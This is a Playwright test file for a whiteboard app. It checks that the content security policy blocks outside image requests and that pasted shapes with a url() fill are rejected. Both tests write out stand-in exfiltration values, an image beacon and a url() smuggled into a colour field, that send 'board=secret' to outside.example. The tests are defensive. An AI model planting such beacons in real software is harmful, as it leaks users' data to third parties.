import { expect, test } from '@playwright/test';
import { elementCount, openBoard } from './utils';

test('an outside image is never requested, wherever the page got it from', async ({ page }) => {
  const requested: string[] = [];
  await page.route('https://outside.example/**', (route) => {
    requested.push(route.request().url());
    return route.abort();
  });
  await page.goto('/');

  const blocked = await page.evaluate(
    () =>
      new Promise<string>((resolve) => {
        document.addEventListener('securitypolicyviolation', ({ effectiveDirective }) => resolve(effectiveDirective));
        new Image().src = 'https://outside.example/leak.png?board=secret';
      }),
  );

  expect(blocked).toBe('img-src');
  expect(requested).toEqual([]);
});

test('a pasted shape whose colour would fetch an address never lands, and a plain one does', async ({ page }) => {
  await openBoard(page);
  await page.mouse.click(600, 400);

  const paste = (fill: string) =>
    page.evaluate((color) => {
      const shape = {
        id: color, type: 'geometry', shape: 'rectangle', angle: 0, opacity: 1, textHeight: 20, strokeWidth: 2,
        points: [[0, 0], [100, 100]], text: { children: [{ text: '' }] }, strokeColor: '#000000', fill: color,
      };
      const clipboardData = new DataTransfer();
      clipboardData.setData('text/html', `<plait>${JSON.stringify({ type: 'elements', data: [shape] })}</plait>`);
      document.dispatchEvent(new ClipboardEvent('paste', { clipboardData, bubbles: true }));
    }, fill);

  await paste('url(https://outside.example/pasted?board=secret)');
  await paste('#ffeaa7');
  await expect(page.locator('.element-host path[fill="#ffeaa7"]')).toHaveCount(1);
  await expect.poll(() => elementCount(page)).toBe(1);
  await expect(page.getByText('Nothing was added')).toBeVisible();
});
